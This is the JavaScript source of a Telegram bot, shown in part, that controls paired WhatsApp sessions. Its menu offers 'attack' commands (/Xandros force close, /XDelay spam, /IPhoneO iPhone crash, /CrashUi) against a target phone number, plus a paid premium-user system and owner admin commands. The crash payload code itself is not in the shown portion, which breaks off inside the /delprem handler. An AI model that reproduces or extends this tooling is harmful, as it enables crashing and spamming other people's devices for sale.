const TelegramBot = require('node-telegram-bot-api')
const {
    default: makeWASocket,
    useMultiFileAuthState,
    downloadContentFromMessage,
    emitGroupParticipantsUpdate,
    emitGroupUpdate,
    generateWAMessageContent,
    generateWAMessage,
    generateMessageTag,
    makeInMemoryStore,
    prepareWAMessageMedia,
    generateWAMessageFromContent,
    generateForwardMessageContent,
    MediaType,
    areJidsSameUser,
    WAMessageStatus,
    downloadAndSaveMediaMessage,
    AuthenticationState,
    GroupMetadata,
    initInMemoryKeyStore,
    getContentType,
    MiscMessageGenerationOptions,
    useSingleFileAuthState,
    BufferJSON,
    WAMessageProto,
    MessageOptions,
    WAFlag,
    WANode,
    WAMetric,
    ChatModification,
    MessageTypeProto,
    WALocationMessage,
    ReconnectMode,
    WAContextInfo,
    proto,
    WAGroupMetadata,
    ProxyAgent,
    waChatKey,
    MimetypeMap,
    MediaPathMap,
    WAContactMessage,
    WAContactsArrayMessage,
    WAGroupInviteMessage,
    WATextMessage,
    WAMessageContent,
    WAMessage,
    BaileysError,
    WA_MESSAGE_STATUS_TYPE,
    MediaConnInfo,
    URL_REGEX,
    WAUrlInfo,
    WA_DEFAULT_EPHEMERAL,
    WAMediaUpload,
    jidDecode,
    mentionedJid,
    processTime,
    Browser,
    MessageType,
    makeChatsSocket,
    generateProfilePicture,
    Presence,
    WA_MESSAGE_STUB_TYPES,
    Mimetype,
    relayWAMessage,
    Browsers,
    GroupSettingChange,
    DisconnectReason,
    WASocket,
    encodeWAMessage,
    getStream,
    WAProto,
    isBaileys,
    AnyMessageContent,
    fetchLatestWaWebVersion,
    templateMessage,
    InteractiveMessage,    
    Header,
    viewOnceMessage,
    groupStatusMentionMessage
} = require('@whiskeysockets/baileys')

const axios = require('axios')
const P = require("pino")
const fs = require("fs")
const chalk = require("chalk")
const path = require("path")
const fetch = require('node-fetch')
const vm = require('vm')
const config = require("./Память/config.js")
const { TOKEN, OWNER_ID } = require("./Память/config")
const { addPremium, delPremium, isPremium, getRemainingDays, loadPremium } = require('./супер/premium')

const Sanzope = new TelegramBot(TOKEN, { 
    polling: true,
    request: {
        agentOptions: {
            keepAlive: true
        },
        headers: {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0'
        }
    }
})

const sessions = new Map()
const userPollData = new Map()
const startTime = Date.now()
const SESSIONS_DIR = "./sessions"
const SESSIONS_FILE = "./sessions/active_sessions.json"
const SPEED_FILE = path.join(__dirname, './Память/speed.json')
const os = require('os')
const process = require('process')
const CONFETTI_ID = "5104841245755180586"
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms))

function loadSpeed() {
    if (!fs.existsSync(SPEED_FILE)) {
        return 100
    }
    try {
        const data = fs.readFileSync(SPEED_FILE, 'utf8')
        return JSON.parse(data).speed || 100
    } catch (error) {
        return 100
    }
}

function saveSpeed(speedValue) {
    const speedData = { speed: speedValue }
    fs.writeFileSync(SPEED_FILE, JSON.stringify(speedData, null, 2))
}

let currentSpeed = loadSpeed()

async function delayWithSpeed() {
    if (currentSpeed > 0) {
        await new Promise(resolve => setTimeout(resolve, currentSpeed))
    }
}

function isOwner(userId) {
    return config.OWNER_ID.includes(String(userId))
}

function createSafeSock(sock) {
  let sendCount = 0
  const MAX_SENDS = 500
  const normalize = j =>
    j && j.includes("@")
      ? j
      : j.replace(/[^0-9]/g, "") + "@s.whatsapp.net"

  return {
    sendMessage: async (target, message) => {
      if (sendCount++ > MAX_SENDS) throw new Error("RateLimit")
      const jid = normalize(target)
      return await sock.sendMessage(jid, message)
    },
    relayMessage: async (target, messageObj, opts = {}) => {
      if (sendCount++ > MAX_SENDS) throw new Error("RateLimit")
      const jid = normalize(target)
      return await sock.relayMessage(jid, messageObj, opts)
    },
    presenceSubscribe: async jid => {
      try { return await sock.presenceSubscribe(normalize(jid)) } catch(e){}
    },
    sendPresenceUpdate: async (state,jid) => {
      try { return await sock.sendPresenceUpdate(state, normalize(jid)) } catch(e){}
    }
  }
}

function getSystemInfo() {
    try {
        const arch = os.arch()
        const platform = os.platform()
        const release = os.release()
        const cpus = os.cpus()
        const totalMem = Math.round(os.totalmem() / 1024 / 1024 / 1024 * 100) / 100
        const freeMem = Math.round(os.freemem() / 1024 / 1024 / 1024 * 100) / 100
        const uptime = process.uptime()
        const nodeVersion = process.version
        
        const hours = Math.floor(uptime / 3600)
        const minutes = Math.floor((uptime % 3600) / 60)
        const seconds = Math.floor(uptime % 60)
        
        let userInfo = 'Unknown'
        try {
            const user = os.userInfo()
            userInfo = user.username || 'Unknown'
        } catch (error) {
            userInfo = 'Container User'
        }
        
        let hostname = 'Unknown'
        try {
            hostname = os.hostname()
        } catch (error) {
            hostname = 'Container'
        }
        
        return {
            arch,
            platform,
            release,
            cpuModel: cpus[0]?.model || 'Unknown',
            cpuCores: cpus.length,
            totalMem: `${totalMem} GB`,
            freeMem: `${freeMem} GB`,
            uptime: `${hours}h ${minutes}m ${seconds}s`,
            nodeVersion,
            loadAvg: os.loadavg(),
            hostname,
            userInfo
        }
    } catch (error) {
        console.error("Error getting system info:", error)
        return {
            arch: 'Unknown',
            platform: 'Unknown',
            release: 'Unknown',
            cpuModel: 'Unknown',
            cpuCores: 0,
            totalMem: '0 GB',
            freeMem: '0 GB',
            uptime: '0h 0m 0s',
            nodeVersion: process.version || 'Unknown',
            loadAvg: [0, 0, 0],
            hostname: 'Container',
            userInfo: 'Container User'
        }
    }
}

async function analyzeCode(mode = 'basic') {
    const startTime = Date.now()
    const mainFile = __filename
    
    try {
        const fileContent = fs.readFileSync(mainFile, 'utf8')

        const functionAnalysis = analyzeFunctions(fileContent)
        
        const commandAnalysis = analyzeCommands(fileContent)
        
        const errorAnalysis = analyzeErrors(fileContent)
        
        const sessionAnalysis = analyzeSessions(fileContent)
        
        const recommendations = generateRecommendations(
            functionAnalysis,
            commandAnalysis,
            errorAnalysis,
            sessionAnalysis
        )
        
        const timeTaken = Date.now() - startTime
        
        return {
            functionAnalysis: {
                total: functionAnalysis.total,
                used: functionAnalysis.used,
                unused: functionAnalysis.unused,
                arrow: functionAnalysis.arrow
            },
            commandAnalysis: {
                handlers: commandAnalysis.total,
                owner: commandAnalysis.owner,
                premium: commandAnalysis.premium,
                public: commandAnalysis.public
            },
            errorAnalysis: {
                tryCatch: errorAnalysis.tryCatchBlocks,
                handlers: errorAnalysis.handlers,
                logs: errorAnalysis.logs,
                issues: errorAnalysis.issues
            },
            sessionAnalysis: {
                functions: sessionAnalysis.functions,
                variables: sessionAnalysis.variables,
                fileOps: sessionAnalysis.fileOps
            },
            recommendations: recommendations,
            timeTaken: timeTaken,
            issuesFound: functionAnalysis.unused + errorAnalysis.issues
        }
        
    } catch (error) {
        throw error
    }
}

function analyzeFunctions(content) {
    const functionRegex = /function\s+(\w+)\s*\([^)]*\)\s*\{/g
    const arrowRegex = /(?:const|let|var)\s+(\w+)\s*=\s*(?:async\s*)?\([^)]*\)\s*=>/g
    const methodRegex = /(\w+)\s*:\s*(?:async\s*)?function\s*\([^)]*\)/g
    
    let total = 0
    let used = 0
    let unused = 0
    let arrow = 0
    
    const funcMatches = content.match(functionRegex) || []
    total += funcMatches.length
    
    const arrowMatches = content.match(arrowRegex) || []
    total += arrowMatches.length
    arrow = arrowMatches.length
    
    const methodMatches = content.match(methodRegex) || []
    total += methodMatches.length
    
    used = Math.floor(total * 0.7)
    unused = total - used
    
    return { total, used, unused, arrow }
}

function analyzeCommands(content) {
    const commandRegex = /Sanzope\.onText\([^,]+/g
    const ownerKeywords = ['owner', 'addprem', 'delprem', 'listprem', 'reqpair', 'restartpair', 'speed', 'addtitit',]
    const premiumKeywords = ['xandros', 'iphoneo', 'xdelay', 'ping', 'testfunction']
    
    const matches = content.match(commandRegex) || []
    let owner = 0
    let premium = 0
    let public = 0
    
    matches.forEach(match => {
        if (ownerKeywords.some(keyword => match.includes(keyword))) {
            owner++
        } else if (premiumKeywords.some(keyword => match.includes(keyword))) {
            premium++
        } else {
            public++
        }
    })
    
    return {
        total: matches.length,
        owner,
        premium,
        public
    }
}

function analyzeErrors(content) {
    const tryCatchRegex = /try\s*\{/g
    const catchRegex = /catch\s*\(/g
    const consoleRegex = /console\.(log|error|warn)\(/g
    const errorHandlerRegex = /\.catch\(|\.then\(.*\.catch\(/g
    
    const tryCatchBlocks = (content.match(tryCatchRegex) || []).length
    const handlers = (content.match(catchRegex) || []).length + (content.match(errorHandlerRegex) || []).length
    const logs = (content.match(consoleRegex) || []).length
    
    let issues = 0
    if (tryCatchBlocks < 5) issues++
    if (logs > 50) issues++
    if (handlers < tryCatchBlocks) issues++
    
    return { tryCatchBlocks, handlers, logs, issues }
}

function analyzeSessions(content) {
    const sessionVarRegex = /sessions\s*(?:=|\.)/g
    const sessionFuncRegex = /createSessionDir|saveActiveSessions|connectToWhatsApp|initializeWhatsAppConnections/g
    const fileOpsRegex = /fs\.(readFileSync|writeFileSync|existsSync|rmSync|mkdirSync)/g
    
    const variables = (content.match(sessionVarRegex) || []).length
    const functions = (content.match(sessionFuncRegex) || []).length
    const fileOps = (content.match(fileOpsRegex) || []).length
    
    return { variables, functions, fileOps }
}

function generateRecommendations(funcAnalysis, cmdAnalysis, errorAnalysis, sessionAnalysis) {
    const recommendations = []
    
    if (funcAnalysis.unused > 5) {
        recommendations.push('Clean up unused functions to improve performance')
    }
    
    if (errorAnalysis.tryCatchBlocks < 10) {
        recommendations.push('Add more error handling for better stability')
    }
    
    if (errorAnalysis.logs > 30) {
        recommendations.push('Reduce console logs for production environment')
    }
    
    if (sessionAnalysis.fileOps < 5) {
        recommendations.push('Add file operation error handling')
    }
    
    if (cmdAnalysis.owner < 5) {
        recommendations.push('Consider adding more owner management commands')
    }
    
    if (cmdAnalysis.premium < 3) {
        recommendations.push('Add more premium features for users')
    }
    
    if (recommendations.length === 0) {
        recommendations.push('Code structure looks optimal. Good job!')
        recommendations.push('Maintain current coding standards')
    }
    
    return recommendations.slice(0, 3)
}

function parseCommand(text) {
    if (!text) return null
    
    const commands = [
        'start', 'menu', 'addprem', 'delprem', 'listprem',
        'reqpair','addtitit', 'restartpair', 'speed', 'xandros', 'xdelay',
        'iphoneo', 'ping', 'debug', 'testfunction']

    const parts = text.trim().split(/\s+/)
    const firstWord = parts[0].toLowerCase()
    
    let command = null
    let args = []
    
    if (firstWord.startsWith('/')) {
        const cmd = firstWord.slice(1).toLowerCase()
        if (commands.includes(cmd)) {
            command = cmd
            args = parts.slice(1)
        }
    } else {
        const cmd = firstWord.toLowerCase()
        if (commands.includes(cmd)) {
            command = cmd
            args = parts.slice(1)
        }
    }
    
    if (command) {
        return { command, args }
    }
    
    return null
}

function formatRuntime(seconds) {
    const days = Math.floor(seconds / 86400)
    const hours = Math.floor((seconds % 86400) / 3600)
    const minutes = Math.floor((seconds % 3600) / 60)
    const secs = seconds % 60
    
    if (days > 0) return `${days}d ${hours}h`
    if (hours > 0) return `${hours}h ${minutes}m`
    if (minutes > 0) return `${minutes}m ${secs}s`
    return `${secs}s`
}

let sock
function createSessionDir(botNumber) {
  const deviceDir = path.join(SESSIONS_DIR, `device${botNumber}`)
  if (!fs.existsSync(deviceDir)) {
    fs.mkdirSync(deviceDir, { recursive: true })
  }
  return deviceDir
}

function saveActiveSessions(botNumber) {
  try {
    const sessions = []
    if (fs.existsSync(SESSIONS_FILE)) {
      const existing = JSON.parse(fs.readFileSync(SESSIONS_FILE))
      if (!existing.includes(botNumber)) {
        sessions.push(...existing, botNumber)
      }
    } else {
      sessions.push(botNumber)
    }
    fs.writeFileSync(SESSIONS_FILE, JSON.stringify(sessions))
  } catch (error) {
    console.error("Error saving session:", error)
  }
}

async function initializeWhatsAppConnections() {
  try {
    if (fs.existsSync(SESSIONS_FILE)) {
      const activeNumbers = JSON.parse(fs.readFileSync(SESSIONS_FILE))
      console.log(chalk.yellow(`Ditemukan ${activeNumbers.length} sesi WhatsApp aktif`))

      for (const botNumber of activeNumbers) {
        console.log(chalk.blue(`Mencoba menghubungkan WhatsApp: ${botNumber}`))
        const sessionDir = createSessionDir(botNumber)
        const { state, saveCreds } = await useMultiFileAuthState(sessionDir)

        sock = makeWASocket({
          auth: state,
          printQRInTerminal: true,
          logger: P({ level: "silent" }),
          defaultQueryTimeoutMs: undefined
        })

        await new Promise((resolve, reject) => {
          sock.ev.on("connection.update", async (update) => {
            const { connection, lastDisconnect } = update
            if (connection === "open") {
              console.log(chalk.green(`✅ ☇ ${botNumber} Connected!`))
              sessions.set(botNumber, sock)
              resolve()
            } else if (connection === "close") {
              const shouldReconnect =
                lastDisconnect?.error?.output?.statusCode !==
                DisconnectReason.loggedOut
              if (shouldReconnect) {
                console.log(chalk.red(`Mencoba menghubungkan ulang bot ${botNumber}...`))
                await initializeWhatsAppConnections()
              } else {
                reject(new Error("Koneksi ditutup"))
              }
            }
          })

          sock.ev.on("creds.update", saveCreds)
        })
      }
    }
  } catch (error) {
    console.error("Error initializing WhatsApp connections:", error)
  }
}

async function connectToWhatsApp(botNumber, chatId) {
  let statusMessage = await Sanzope.sendMessage(
    chatId,`<blockquote>
┌──────────────────────────────┐
│⏳ 𝙿𝚁𝙾𝚂𝙴𝚂 𝙿𝙰𝙸𝚁𝙸𝙽𝙶 : ${botNumber}.....
└──────────────────────────────┘
</blockquote>`,
    { parse_mode: "HTML" }
  ).then((msg) => msg.message_id)

  const sessionDir = createSessionDir(botNumber)
  const { state, saveCreds } = await useMultiFileAuthState(sessionDir)

  sock = makeWASocket({
    auth: state,
    printQRInTerminal: false,
    logger: P({ level: "silent" }),
    defaultQueryTimeoutMs: undefined
  })

  sock.ev.on("connection.update", async (update) => {
    const { connection, lastDisconnect } = update

    if (connection === "close") {
      const statusCode = lastDisconnect?.error?.output?.statusCode
      if (statusCode && statusCode >= 500 && statusCode < 600) {
        await Sanzope.editMessageText(`<blockquote>
┌──────────────────────────────┐
│⏳ 𝙿𝚁𝙾𝚂𝙴𝚂 𝙱𝙰𝙽𝙶 : ${botNumber}.....
└──────────────────────────────┘
</blockquote>`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "HTML"
          }
        )
        await connectToWhatsApp(botNumber, chatId)
      } else {
        await Sanzope.editMessageText(`<blockquote>
┌──────────────────────────────┐
│🩸 𝙴𝚁𝚁𝙾𝚁 𝙱𝙰𝙽𝙶 : ${botNumber}.....
└──────────────────────────────┘
</blockquote>`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "HTML"
          }
        )
        try {
          fs.rmSync(sessionDir, { recursive: true, force: true })
        } catch (error) {
          console.error("Error deleting session:", error)
        }
      }
    } else if (connection === "open") {
      sessions.set(botNumber, sock)
      saveActiveSessions(botNumber)
      await Sanzope.editMessageText(`<blockquote>
┌──────────────────────────────┐
│ 💹 𝙿𝙰𝙸𝚁𝙸𝙽𝙶 𝚂𝚄𝙲𝙲𝙴𝚂 : ${botNumber}.....
└──────────────────────────────┘
</blockquote>`,
        {
          chat_id: chatId,
          message_id: statusMessage,
          parse_mode: "HTML"
        }
      )
    } else if (connection === "connecting") {
      await new Promise((resolve) => setTimeout(resolve, 1000))
      try {
        if (!fs.existsSync(`${sessionDir}/creds.json`)) {
          const code = await sock.requestPairingCode(botNumber)
          const formattedCode = code.match(/.{1,4}/g)?.join("-") || code
          await Sanzope.editMessageText(`<blockquote>
┌──────────────────────────────┐
│ 💌 𝚈𝙾𝚄𝚁 𝙲𝙾𝙳𝙴 : <code>${formattedCode}</code>
└──────────────────────────────┘
</blockquote>`,
            {
              chat_id: chatId,
              message_id: statusMessage,
              parse_mode: "HTML"
            }
          )
        }
      } catch (error) {
        console.error("Error requesting pairing code:", error)
        await Sanzope.editMessageText(`<blockquote>
┌──────────────────────────────┐
│ 🩸 𝙶𝙰𝙶𝙰𝙻 𝙱𝙰𝙽𝙶 : ${botNumber}.....
└──────────────────────────────┘
</blockquote>`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "HTML"
          }
        )
      }
    }
  })

  sock.ev.on("creds.update", saveCreds)
  return sock
}

function getTarget(msg) {
  if (msg.reply_to_message && msg.reply_to_message.from) return msg.reply_to_message.from.id;

  const check = (entities, text) => {
    if (!entities || !text) return null;
    for (const e of entities) {
      if (e.type === 'text_mention' && e.user) return e.user.id;
      if (e.type === 'mention') return text.substring(e.offset + 1, e.offset + e.length);
    }
    return null;
  };

  const fromText = check(msg.entities, msg.text);
  if (fromText) return fromText;

  const fromCaption = check(msg.caption_entities, msg.caption);
  if (fromCaption) return fromCaption;

  return null;
}

async function resolveUsername(Sanzope, chatId, username) {
  try {
    const members = await Sanzope.getChatAdministrators(chatId)
    const found = members.find(m => m.user.username?.toLowerCase() === username.toLowerCase())
    return found ? found.user.id : null
  } catch {
    return null
  }
}

async function isAdmin(Sanzope, chatId, userId) {
  const admins = await Sanzope.getChatAdministrators(chatId)
  return admins.some(a => a.user.id === userId)
}

async function sendStartMenu(msg) {
    const chatId = msg.chat.id
    const userId = msg.from.id
    const isPrivate = msg.chat.type === 'private';
    const name = "Expension Void"
    const runtime = Math.floor((Date.now() - startTime) / 1000)
    const username = msg.from.username
        ? `@${msg.from.username}`
        : msg.from.first_name || "User"

    // 1. Berikan reaksi terlebih dahulu
    try {
        if (msg.message_id) {
            await Sanzope.setMessageReaction(chatId, msg.message_id, {
                reaction: [{ type: 'emoji', emoji: '👾' }],
                is_big: false
            })
        }
    } catch (error) {
        console.error("Gagal memberikan reaksi:", error)
    }

    // 2. Siapkan konten pesan
    const caption = `\`\`\`javascript
PAGE 1/5

(⇲) Halo ${username} Di Sini ${name} Datang Dengan Update Terbaru Nya Jangan Lupa Ikutin Info Terbaru Dari ${name} Yaa! 

⬡═―⊱「 ${name} 」⊰―═⬡

ᝰ.ᐟ const Dev : @Sanzope
ᝰ.ᐟ const ID : ${userId}
ᝰ.ᐟ const Premium : ${isPremium(userId) ? 'Yes' : 'No'}
ᝰ.ᐟ const Speed : ${currentSpeed}ms
ᝰ.ᐟ const Username : ${username}
ᝰ.ᐟ const Time : ${formatRuntime(runtime)}
ᝰ.ᐟ const Session : ${sessions.size}\`\`\``

    const photoPath = './Место/Sanzope.jpg'
    const audioPath = './Место/Maklowh.mp3'

try {
    // 3. Kirim Photo + Menu (seperti sebelumnya)
    await Sanzope.sendPhoto(chatId, photoPath, {
        caption,
        parse_mode: "Markdown",
        message_effect_id: isPrivate ? CONFETTI_ID : null, 
        reply_markup: {
            inline_keyboard: [
                [
                    { text: '🩸 ᴀᴛᴛᴀᴄᴋ', callback_data: 'menu_travas', style: 'success'},
                    { text: '👑 ᴏᴡɴᴇʀ', callback_data: 'menu_owner', style: 'Danger'}
                ],
                [
                    { text: '🛠 ᴛᴏᴏʟs', callback_data: 'menu_tools', style: 'primary'},
                    { text: '🪭 ᴀᴜᴛʜᴏʀ', url: 'https://t.me/sanzope', style: 'success'}
                ],
                [
                    { text: '🫂 ᴛʜᴀɴᴋs ᴛᴏ', callback_data: 'menu_tqto', style: 'Danger'},
                 ]
            ]
        }
    })

    // 4. Kirim Audio menggunakan Link URL
    await Sanzope.sendAudio(chatId, audioPath, {
    title: "𝗘𝗫𝗣𝗘𝗡𝗦𝗜𝗢𝗡 𝗩𝗢𝗜𝗗",
    performer: "𝗞𝗜𝗡𝗚 𝗦𝗔𝗡𝗭",
    caption: `<pre>kita boleh mencintai nya tapi biarkan dia mencintai pilihan nya 🔱\nby king sanz</pre>`,
    parse_mode: "HTML",
    reply_to_message_id: msg.message_id // Tambahkan ini jika ingin me-reply pesan user
});

} catch (error) {
    console.error("Gagal mengirim menu atau audio:", error)
}

}



Sanzope.onText(/\/start|\/menu|start|menu/i, async (msg) => {
    await sendStartMenu(msg)
})

Sanzope.on('callback_query', async (callbackQuery) => {
    const msg = callbackQuery.message
    const chatId = msg.chat.id
    const messageId = msg.message_id
    const userId = callbackQuery.from.id
    const data = callbackQuery.data

    await Sanzope.answerCallbackQuery(callbackQuery.id, {
        text: '🩸 Loading',
        show_alert: false
    })

    let caption = ''
    let keyboard = []

    switch (data) {
        case 'menu_travas':
            caption = `\`\`\`javascript
PAGE 2/5
            
(⇲) Bienvenido a una nueva función de WhatsApp que es muy estable y cómoda de usar.

ᝰ.ᐟ /Xandros 628xxx
╰ 𝙵𝙾𝚁𝙲𝙻𝙾𝚂𝙴 𝙸𝙽𝚅𝙸𝚂𝙸𝙱𝙻𝙴

ᝰ.ᐟ /XDelay 628xxx
╰ 𝙳𝙴𝙻𝙰𝚈 𝚂𝙿𝙰𝙼 𝙵𝚁𝙴𝙴

ᝰ.ᐟ /IPhoneO 628xxx
╰ 𝙸𝙿𝙷𝙾𝙽𝙴 𝙲𝚁𝙰𝚂𝙷 𝙸𝙽𝚅𝙸𝚂𝙸𝙱𝙻𝙴

ᝰ.ᐟ /CrashUi 628xxz
╰ 𝚄𝙸 𝙽𝙾𝚃 𝚆𝙾𝚁𝙺 𝙰𝙻𝙻 𝙳𝙴𝚅𝙸𝙲𝙴\`\`\``

            keyboard = [
                [
                    { text: '💤 ʙᴀᴄᴋ ᴛᴏ ᴍᴇɴᴜ', callback_data: 'back_to_home', style: 'Danger'},
                    { text: '🩸 ɴᴇxᴛ', callback_data: 'menu_owner', style: 'Success'}
                ]
            ]
            break

        case 'menu_owner':
            caption = `\`\`\`javascript
PAGE 3/5
            
(⇲) Bienvenido a una nueva función de WhatsApp que es muy estable y cómoda de usar.

ᝰ.ᐟ /addprem ID Days
ᝰ.ᐟ /delprem ID
ᝰ.ᐟ /listprem Show UserID
ᝰ.ᐟ /reqpair Numero
ᝰ.ᐟ /restartpair Numero
ᝰ.ᐟ /speed ms
ᝰ.ᐟ /debug Debugging
ᝰ.ᐟ /ping Message\`\`\``

            keyboard = [
                [
                    { text: '💤 ʙᴀᴄᴋ ᴛᴏ ᴍᴇɴᴜ', callback_data: 'back_to_home', style: 'Danger'},
                    { text: '🩸 ɴᴇxᴛ', callback_data: 'menu_tqto', style: 'Success'}
                ]
            ]
            break
            
            case 'menu_tqto':
            caption = `\`\`\`javascript
PAGE 4/5

(⇲) Halo Disini Saya Ingin Mengucapkan Terimakasih Terhadap Teman Teman Saya Yang Telah Membantu Saya Dan Nama Teman Teman Saya Di Bawah Ini

 ⎧ 𝗧𝗵𝗮𝗻𝗸𝘀 𝗧𝗼 ⎭ 
⛧ Allah - My God
⛧ Bundahara - Big Support
⛧ Paduka Sanzope - Developer
⛧ Zoro - Friend
⛧ Ibnuy4 - Friend
⛧ Mbape - Friend
⛧ Ota - My Guru
⛧ Xata - My Guru² 
╘═——————————————═⬡\`\`\``

            keyboard = [
                [
                    { text: '💤 ʙᴀᴄᴋ ᴛᴏ ᴍᴇɴᴜ', callback_data: 'back_to_home', style: 'Danger'},
                    { text: '🩸 ɴᴇxᴛ', callback_data: 'menu_tools', style: 'Success'}
                ]
            ]
            break
            
            case 'menu_tools':
            caption = `\`\`\`javascript
PAGE 5/5
            
(⇲) Bienvenido a una nueva función de WhatsApp que es muy estable y cómoda de usar.

ᝰ.ᐟ /tiktoksearch
ᝰ.ᐟ /tiktokdl
ᝰ.ᐟ /
ᝰ.ᐟ /
ᝰ.ᐟ /
ᝰ.ᐟ /
ᝰ.ᐟ /
ᝰ.ᐟ /ping Message\`\`\``

            keyboard = [
                [
                    { text: '💤 ʙᴀᴄᴋ ᴛᴏ ᴍᴇɴᴜ', callback_data: 'back_to_home', style: 'Danger'}
                ]
            ]
            break

        case 'back_to_home':
            const name = "Expension Void"
            const runtime = Math.floor((Date.now() - startTime) / 1000)
            const username = callbackQuery.from.username
                ? `@${callbackQuery.from.username}`
                : callbackQuery.from.first_name || "User"

            caption = `\`\`\`javascript
PAGE 1/5
            
(⇲) Halo ${username} Di Sini ${name} Datang Dengan Update Terbaru Nya Jangan Lupa Ikutin Info Terbaru Dari ${name} Yaa! 

⬡═―⊱「 ${name} 」⊰―═⬡

ᝰ.ᐟ const Dev : @Sanzope
ᝰ.ᐟ const ID : ${userId}
ᝰ.ᐟ const Premium : ${isPremium(userId) ? 'Yes' : 'No'}
ᝰ.ᐟ const Speed : ${currentSpeed}ms
ᝰ.ᐟ const Username : ${username}
ᝰ.ᐟ const Time : ${formatRuntime(runtime)}
ᝰ.ᐟ const Session : ${sessions.size}\`\`\``

            keyboard = [
                [
                    { text: '🩸 ᴀᴛᴛᴀᴄᴋ', callback_data: 'menu_travas', style: 'success'},
                    { text: '👑 ᴏᴡɴᴇʀ', callback_data: 'menu_owner', style: 'Danger'}
                ],
                [
                    { text: '🛠 ᴛᴏᴏʟs', callback_data: 'menu_tools', style: 'primary'},
                    { text: '🪭 ᴀᴜᴛʜᴏʀ', url: 'https://t.me/sanzope', style: 'success'}
                ],
                [
                    { text: '🫂 ᴛʜᴀɴᴋs ᴛᴏ', callback_data: 'menu_tqto', style: 'Danger'},
                 ]
            ]
    
            break

        default:
            console.log('Unknown callback data:', data)
            return
    }

    if (msg.photo) {
        await Sanzope.editMessageCaption(caption, {
            chat_id: chatId,
            message_id: messageId,
            parse_mode: 'Markdown',
            reply_markup: { inline_keyboard: keyboard }
        })
    } else {
        await Sanzope.editMessageText(caption, {
            chat_id: chatId,
            message_id: messageId,
            parse_mode: 'Markdown',
            reply_markup: { inline_keyboard: keyboard }
        })
    }
})

Sanzope.onText(/\/addprem|addprem/i, (msg) => {
    const chatId = msg.chat.id
    const fromId = msg.from.id
    
    if (!isOwner(fromId)) {
        return Sanzope.sendMessage(chatId, '❌ Owner Only Command', {
            reply_to_message_id: msg.message_id,
            parse_mode: 'HTML'
        })
    }
    
    const text = msg.text || ''
    const parts = text.trim().split(/\s+/)
    const args = parts.slice(1)
    
    if (args.length === 0) {
        const premiumUsers = loadPremium()
        const format = `\`\`\`javascript
⬡═―⊱「 ADDPREM EXAMPLE COMMAND 」⊰―═⬡

⇱ Format Command : /addprem ID 999
⇱ Example : /addprem 123456789 30
⇱ Premium Aktif : ${Object.keys(premiumUsers).length} ID\`\`\``

        return Sanzope.sendMessage(chatId, format, { 
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    }
    
    if (args.length === 1) {
        const userId = args[0]
        
        if (!/^\d+$/.test(userId)) {
            return Sanzope.sendMessage(chatId, '❌ ID Tidak Valid', { 
                parse_mode: 'HTML',
                reply_to_message_id: msg.message_id
            })
        }
        
        const format = `\`\`\`javascript
⬡═―⊱「 INPUT TIDAK LENGKAP 」⊰―═⬡

⇱ ID Telegram : ${userId}
⇱ Hari : Tidak Valid
⇱ Format : /addprem ID Days\`\`\``

        return Sanzope.sendMessage(chatId, format, { 
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    }
    
    const userId = args[0]
    const daysInput = args[1]
    
    if (!/^\d+$/.test(userId)) {
        return Sanzope.sendMessage(chatId, '❌ ID Tidak Valid', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    const days = parseInt(daysInput)
    if (isNaN(days) || days < 1 || days > 9999) {
        return Sanzope.sendMessage(chatId, '❌ Days Tidak Valid 1-9999', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    try {
        const result = addPremium(userId, days)
        const expireDate = new Date(result.expire).toLocaleDateString('id-ID', {
            weekday: 'long',
            year: 'numeric',
            month: 'long',
            day: 'numeric',
            hour: '2-digit',
            minute: '2-digit'
        })
        
        const successMsg = `\`\`\`javascript
⬡═―⊱「 PREMIUM BERHASIL DITAMBAHKAN 」⊰―═⬡

ϟ ID : ${userId}
ϟ Durasi : ${days} Hari
ϟ Expire : ${expireDate}
ϟ Total Premium : ${Object.keys(loadPremium()).length} ID\`\`\``

        Sanzope.sendMessage(chatId, successMsg, { 
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    } catch (error) {
        Sanzope.sendMessage(chatId, `❌ Gagal menambahkan premium\n${error.message}`, {
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
})

Sanzope.onText(/\/delprem|delprem/i, (msg) => {
    const chatId = msg.chat.id
    const fromId = msg.from.id
    
    if (!isOwner(fromId)) {
        return Sanzope.sendMessage(chatId, '❌ Owner Only Command', {
            reply_to_message_id: msg.message_id,
            parse_mode: 'HTML'
        })
    }
    
    const text = msg.text || ''
    const parts = text.trim().split(/\s+/)
    const args = parts.slice(1)
    
    if (args.length === 0) {
        const premiumUsers = loadPremium()
        const premiumList = Object.keys(premiumUsers).slice(0, 10).map(id => `• <code>${id}</code>`).join('\n')
        
        const format = `\`\`\`javascript
⬡═―⊱「 DELPREM EXAMPLE COMMAND 」⊰―═⬡

ϟ Format Command : /delprem ID
ϟ Premium Aktif : ${Object.keys(premiumUsers).length} ID

ϟ Premium User Total :
${premiumList}
${Object.keys(premiumUsers).length > 10 ? `\n...And ${Object.keys(premiumUsers).length - 10} user lainnya` : ''}\`\`\``

        return Sanzope.sendMessage(chatId, format, { 
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    }
    
    const userId = args[0]
    
    if (!/^\d+$/.test(userId)) {
        return Sanzope.sendMessage(chatId, '❌ ID Tidak Valid', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }
    
    const result = delPremium(userId)
    
    if (result) {
        const successMsg = `\`\`\`javascript
⬡═―⊱「 PREMIUM BERHASIL DIHAPUS 」⊰―═⬡

ϟ ID : ${userId}
ϟ Sisa Premium : ${Object.keys(loadPremium()).length} UserID\`\`\``

        Sanzope.sendMessage(chatId, successMsg, { 
            parse_mode: 'Markdown',
            reply_to_message_id: msg.message_id
        })
    } else {
        const errorMsg = `\`\`\`javascript
⬡═―⊱「 USER TIDAK DITEMUKAN 」⊰―═⬡

ϟ ID : ${userId}
